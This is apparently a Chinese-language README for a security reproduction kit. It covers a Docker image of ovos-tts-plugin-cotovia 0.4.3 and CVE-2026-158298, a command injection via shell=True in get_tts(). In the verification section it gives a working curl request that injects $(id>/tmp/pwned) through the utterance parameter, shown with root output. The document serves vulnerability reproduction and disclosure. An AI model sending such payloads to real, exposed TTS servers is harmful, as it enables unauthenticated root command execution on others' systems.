# ovos-tts-plugin-cotovia 0.4.3 —— 漏洞复现镜像 + CVE-2026-158298 复现交付

本目录是交付根目录：一个 **ovos-tts-plugin-cotovia 0.4.3**（+ ovos-tts-server 1.13.4）通用复现镜像
（`role=repro`），以及 CVE-2026-158298（`CotoviaTTSPlugin.get_tts()` 用 `subprocess.call(shell=True)`
拼接 `echo "{sentence}"` → 未认证的 ovos-tts-server 客户端可经 `$()`/反引号执行任意命令）的
PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar 校验和、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-158298.md`
- PoC：`poc/cve-2026-158298.py`；证据：`evidence/CVE-2026-158298.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-158298-nvd-candidates.md`（命中 1、候选 0、已选 0，无需扩张）

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158298 | PASS | 58 | evidence/CVE-2026-158298.pcap | poc/cve-2026-158298.py | REPORT-CVE-2026-158298.md | unauthenticated /v2/synthesize executed injected shell commands via $() and backticks (id -> uid=0(root) gid=0(root) groups=0(root); hostname -> 9b2193e51861) with nonce RV-e0ef41153efa91f806434313; benign/escaped controls fired no callback |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像

- tag：`ovos-tts-plugin-cotovia:0.4.3`；digest：`sha256:c0699281caba509d05c6b3389c8298a9279a6622c4b2d9027d73f838a2b57e92`
- 交付 tar：项目根 `*.tar`（`tar_sha256=5b6ea3f31534c0626eab5b1dd072fbe501290ebdfe0baafb7b91cad6a3d689de`，
  `tar_bytes=212764672`）；校验和以 `MANIFEST.json` 为准，没有 `.tar.sha256` 伴生文件
- 构建：`docker.1ms.run/library/python:3.12-slim` + `apt libasound2` + `pip install ovos-tts-server==1.13.4`
  （拉入 `ovos-plugin-manager==2.2.0`、`ovos-config==2.1.1`、`ovos-utils==0.8.5`、`fastapi==0.168.4`、
  `uvicorn==0.58.0`）+ `pip install --no-deps ovos-tts-plugin-cotovia==0.4.3`（受影响版本）。
- cotovia 引擎资产：上游 0.5.1a1 sdist 里的 `cotovia_x86_64` 与 `data/lang`；`/usr/bin/cotovia` 是
  包装脚本（先跑真实二进制，缺原厂语音库时回退写 0.1s 静音 WAV，让 TTS API 保持可用）。
- 构建文件（Dockerfile、`mycroft.conf`、assets）已归档到兄弟目录 `ovos-tts-plugin-cotovia_0.4.3_build/`。
- 镜像本身不含私有命名空间前缀；需要前缀时由使用者自行 tag。

## 导入镜像

```bash
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':0\.4\.3$' | head -1)
echo "$IMG"                 # ovos-tts-plugin-cotovia:0.4.3
sha256sum *.tar             # 与 MANIFEST.json 的 image.tar_sha256 / tar_bytes 对照
```

## 启动

```bash
docker run -d --name cotovia-158298 -p 127.0.0.1:19666:9666 "$IMG"
for i in $(seq 1 30); do
  curl -s --noproxy '*' -m 2 http://127.0.0.1:19666/status | grep -q '"status":"ok"' && break; sleep 1
done
docker port cotovia-158298      # 9666/tcp -> 127.0.0.1:19666
```

- 容器内 `:9666` = ovos-tts-server 1.13.4，加载 `ovos-tts-plugin-cotovia` 0.4.3；
  配置在 `/etc/mycroft/mycroft.conf`（`voice=iago`、`lang=gl-es`、`bin=/usr/bin/cotovia`、
  `data_path=/usr/share/cotovia/data`）。
- **没有默认凭据**：服务端没有认证，也不需要任何账号（这正是 CVE 的前提）。
- 用 `-P` 时端口每次重新分配，必须 `docker port <容器名>` 现查；上面示例用固定映射 `-p` 方便抓包过滤。

## 一键验证

```bash
curl -s --noproxy '*' http://127.0.0.1:19666/status
# {"status":"ok","plugin":"ovos-tts-plugin-cotovia","langs":["es-gl","es-es"],"default_lang":"gl-es","default_model":null,"default_voice":"iago"}

curl -s --noproxy '*' -o /tmp/hola.wav -w '%{http_code} %{content_type} %{size_download}\n' \
  'http://127.0.0.1:19666/v2/synthesize?utterance=hola%20mundo'        # 200 audio/x-wav 3244

# 手动验证注入（容器内留证据）
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'http://127.0.0.1:19666/v2/synthesize?utterance=hola%20%24%28id%3E%2Ftmp%2Fpwned%29'
docker exec cotovia-158298 cat /tmp/pwned     # uid=0(root) gid=0(root) groups=0(root)
```

完整复现（PoC + 抓包 + nonce 校验 + 回写 MANIFEST）见 `REPORT-CVE-2026-158298.md` §4，核心命令：

```bash
bash <kit>/scripts/repro-verify.sh poc/cve-2026-158298.py \
     --target http://127.0.0.1:19666 --cve CVE-2026-158298 \
     --capture-port 19666 --project . --update-manifest
```

## 已知现象（别以为是坏的）

- 合成出来的是 **0.1 秒静音 WAV**（3244 字节）：原厂 cotovia 语音库是 SourceForge 上的独立包
  （iago 148 MB / sabela 441 MB），没有打进镜像；`/usr/bin/cotovia` 在缺语音库时写静音 WAV 兜底。
  这不影响漏洞复现——注入点在插件 0.4.3 的 `get_tts()`（`echo "{sentence}" | ...` + `shell=True`）。
- 启动日志里有 `old style entrypoint detected for plugin 'ovos-tts-plugin-cotovia'`
  警告（插件用的是旧式 `mycroft.plugin.tts` entry point），正常现象。
- TTS 结果按句子做了缓存；同一 `utterance` 第二次请求会直接返回缓存音频、不再调用 `get_tts()`。
  PoC 每次都把本次 nonce 放进 payload，保证走 fresh synth。
- 注入命令以容器内的进程用户身份执行（本镜像里是 `root`）。

## 安全声明

- 镜像里的服务**没有认证**，且能执行任意命令。只用于本地复现，**严禁暴露到公网或任何不可信网络**；
  用完 `docker rm -f cotovia-158298`。
- 不要在这个容器里放任何真实凭据或数据。

## 这个环境不展示什么（边界）

- 不展示 cotovia 的真实语音合成质量（缺原厂语音库，见上）。
- 镜像只装了受影响版本 0.4.3，**没有**同时装修复版 0.5.1a1 做对照容器；修复对照是源码静态核对
  （0.5.1a1 改成 `subprocess.run([...], input=...)`，无 shell）。
- 只动态验证了 `GET /v2/synthesize?utterance=` 入口；`/synthesize/{utterance}` 未单独跑（同一调用链）。
- 没测试 `voice`/`lang`/`pitch_scale_factor`/`time_scale_factor` 等其它查询参数能否注入。
